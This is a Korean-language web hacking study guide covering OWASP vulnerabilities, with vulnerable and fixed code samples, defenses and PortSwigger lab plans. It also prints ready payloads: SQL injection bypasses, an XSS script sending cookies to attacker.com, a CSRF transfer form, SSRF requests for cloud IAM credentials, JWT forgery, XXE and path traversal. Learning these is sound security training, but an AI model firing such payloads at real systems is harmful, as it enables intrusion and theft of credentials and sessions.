# Phase 2: 웹 해킹

> 화이트해커의 핵심 스킬 - OWASP Top 10 취약점 마스터

## 학습 플랫폼

**필수:** [PortSwigger Web Security Academy](https://portswigger.net/web-security)
- 무료, 체계적, 실습 환경 제공
- 난이도별 랩 제공
- 모든 취약점 커버

---

## 1. SQL Injection (SQLi)

### 개념

사용자 입력이 SQL 쿼리에 삽입되어 데이터베이스를 조작할 수 있는 취약점

### 백엔드 개발자가 자주 보는 코드

```java
// 취약한 코드 (절대 이렇게 하면 안 됨)
String query = "SELECT * FROM users WHERE username = '" + username + "'";

// 안전한 코드 (Prepared Statement)
String query = "SELECT * FROM users WHERE username = ?";
PreparedStatement stmt = conn.prepareStatement(query);
stmt.setString(1, username);
```

### 공격 유형

```
1. In-band SQLi (결과가 직접 보임)
   ├── UNION-based: UNION SELECT로 데이터 추출
   └── Error-based: 에러 메시지로 정보 획득

2. Blind SQLi (결과가 안 보임)
   ├── Boolean-based: 참/거짓으로 데이터 추측
   └── Time-based: 응답 시간으로 데이터 추측

3. Out-of-band SQLi
   └── DNS, HTTP 요청으로 데이터 전송
```

### 기본 페이로드

```sql
-- 인증 우회
' OR '1'='1
' OR '1'='1'--
admin'--

-- UNION 공격 (컬럼 수 파악)
' UNION SELECT NULL--
' UNION SELECT NULL,NULL--
' UNION SELECT NULL,NULL,NULL--

-- 데이터 추출
' UNION SELECT username,password FROM users--

-- DB 버전 확인
' UNION SELECT @@version--      # MySQL
' UNION SELECT version()--      # PostgreSQL
' UNION SELECT banner FROM v$version-- # Oracle
```

### PortSwigger 랩 순서

1. SQL injection vulnerability in WHERE clause
2. SQL injection UNION attack (컬럼 수 파악)
3. SQL injection UNION attack (데이터 추출)
4. Blind SQL injection with conditional responses
5. Blind SQL injection with time delays

---

## 2. Cross-Site Scripting (XSS)

### 개념

악성 스크립트가 사용자 브라우저에서 실행되는 취약점

### 유형

```
1. Reflected XSS
   └── URL 파라미터 → 응답에 반영 → 즉시 실행
   └── 예: search?q=<script>alert(1)</script>

2. Stored XSS
   └── 입력 → DB 저장 → 페이지 로드 시 실행
   └── 예: 게시판 글, 댓글

3. DOM-based XSS
   └── JavaScript가 DOM을 조작할 때 발생
   └── 서버 거치지 않음
```

### 기본 페이로드

```html
<!-- 기본 -->
<script>alert(1)</script>

<!-- 이벤트 핸들러 -->
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
<body onload=alert(1)>

<!-- 필터 우회 -->
<ScRiPt>alert(1)</ScRiPt>
<script>alert`1`</script>
<img src=x onerror="alert(1)">

<!-- 쿠키 탈취 -->
<script>document.location='http://attacker.com/?c='+document.cookie</script>
```

### 방어 기법 이해 (우회하려면 알아야 함)

```
1. 출력 인코딩
   < → &lt;
   > → &gt;
   " → &quot;

2. CSP (Content Security Policy)
   script-src 'self'

3. HttpOnly 쿠키
   JavaScript로 쿠키 접근 불가
```

### PortSwigger 랩 순서

1. Reflected XSS into HTML context
2. Stored XSS into HTML context
3. DOM XSS in document.write sink
4. Reflected XSS with angle brackets HTML-encoded
5. XSS with CSP bypass

---

## 3. Cross-Site Request Forgery (CSRF)

### 개념

인증된 사용자가 의도하지 않은 요청을 보내게 하는 공격

### 공격 시나리오

```
1. 피해자가 bank.com에 로그인 (세션 유지)
2. 공격자가 악성 페이지 전송
3. 피해자가 악성 페이지 열람
4. 자동으로 bank.com에 송금 요청 전송
5. 브라우저가 자동으로 쿠키 포함
```

### 공격 코드 예시

```html
<!-- 자동 제출 폼 -->
<form action="https://bank.com/transfer" method="POST">
  <input type="hidden" name="to" value="attacker">
  <input type="hidden" name="amount" value="10000">
</form>
<script>document.forms[0].submit();</script>

<!-- 이미지 태그 (GET 요청) -->
<img src="https://bank.com/transfer?to=attacker&amount=10000">
```

### 방어 기법

```
1. CSRF 토큰
   - 매 요청마다 랜덤 토큰 검증

2. SameSite 쿠키
   - SameSite=Strict: 외부 사이트에서 쿠키 전송 안 함

3. Referer 검증
   - 요청 출처 확인
```

---

## 4. Server-Side Request Forgery (SSRF)

### 개념

서버가 공격자가 지정한 URL로 요청을 보내게 하는 공격

### 위험성

```
1. 내부 네트워크 접근
   - http://127.0.0.1/admin
   - http://192.168.1.1/

2. 클라우드 메타데이터
   - http://169.254.169.254/  (AWS)
   - IAM 자격증명 탈취 가능

3. 내부 서비스 공격
   - Redis, Memcached 등
```

### 페이로드

```
# 기본
http://127.0.0.1/admin
http://localhost/admin

# 필터 우회
http://127.0.0.1:80/
http://127.1/
http://0.0.0.0/
http://[::1]/

# 클라우드 메타데이터
http://169.254.169.254/latest/meta-data/
http://169.254.169.254/latest/meta-data/iam/security-credentials/
```

---

## 5. Insecure Direct Object Reference (IDOR)

### 개념

권한 검증 없이 객체에 직접 접근할 수 있는 취약점

### 예시

```
# 내 프로필
GET /api/users/123/profile

# 다른 사람 프로필 (ID만 변경)
GET /api/users/124/profile  ← 접근 가능하면 IDOR!

# 파일 다운로드
GET /download?file=report_123.pdf
GET /download?file=report_124.pdf  ← 다른 사용자 파일
```

### 탐지 방법

```
1. URL 파라미터에 숫자 ID 있는지 확인
2. ID 값 변경해서 요청
3. 다른 사용자 데이터 접근 가능한지 확인
```

### 백엔드 개발자로서 알아야 할 것

```java
// 취약한 코드
@GetMapping("/api/orders/{orderId}")
public Order getOrder(@PathVariable Long orderId) {
    return orderRepository.findById(orderId);  // 권한 체크 없음!
}

// 안전한 코드
@GetMapping("/api/orders/{orderId}")
public Order getOrder(@PathVariable Long orderId, @AuthUser User user) {
    Order order = orderRepository.findById(orderId);
    if (!order.getUserId().equals(user.getId())) {
        throw new ForbiddenException();
    }
    return order;
}
```

---

## 6. Authentication 취약점

### 유형

```
1. 브루트포스
   - 비밀번호 무한 시도
   - 계정 잠금 없음

2. 기본 자격증명
   - admin:admin
   - test:test

3. 비밀번호 재설정 취약점
   - 예측 가능한 토큰
   - 토큰 만료 없음

4. JWT 취약점
   - 알고리즘 none으로 변경
   - 약한 시크릿 키
```

### JWT 공격

```python
# 원본 JWT
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VyIjoibm9ybWFsIn0.xxxxx

# 디코딩
Header: {"alg": "HS256", "typ": "JWT"}
Payload: {"user": "normal"}

# 공격 1: 알고리즘을 none으로
Header: {"alg": "none", "typ": "JWT"}
Payload: {"user": "admin"}

# 공격 2: 약한 시크릿 키 크랙
hashcat -m 16500 jwt.txt wordlist.txt
```

---

## 7. 기타 중요 취약점

### XXE (XML External Entity)

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<foo>&xxe;</foo>
```

### Insecure Deserialization

```java
// 신뢰할 수 없는 데이터 역직렬화 → RCE 가능
ObjectInputStream ois = new ObjectInputStream(userInput);
Object obj = ois.readObject();  // 위험!
```

### Path Traversal

```
# 기본
../../../etc/passwd

# 인코딩
..%2F..%2F..%2Fetc/passwd
....//....//....//etc/passwd
```

---

## 학습 체크리스트

### 1개월차
- [ ] SQLi - PortSwigger 모든 Apprentice 랩
- [ ] XSS - PortSwigger 모든 Apprentice 랩
- [ ] CSRF 기본 개념 및 실습

### 2개월차
- [ ] SQLi - Practitioner 랩
- [ ] XSS - Practitioner 랩
- [ ] SSRF, IDOR 실습

### 3개월차
- [ ] Authentication 취약점
- [ ] XXE, Deserialization
- [ ] Expert 랩 도전

### 4개월차
- [ ] DVWA 전체 취약점 실습
- [ ] HackTheBox 웹 머신 시작
- [ ] 버그바운티 프로그램 탐색

---

## 다음 단계

웹 해킹 기초를 익혔다면 [03-tools.md](./03-tools.md)에서 도구 사용법을 배웁니다.
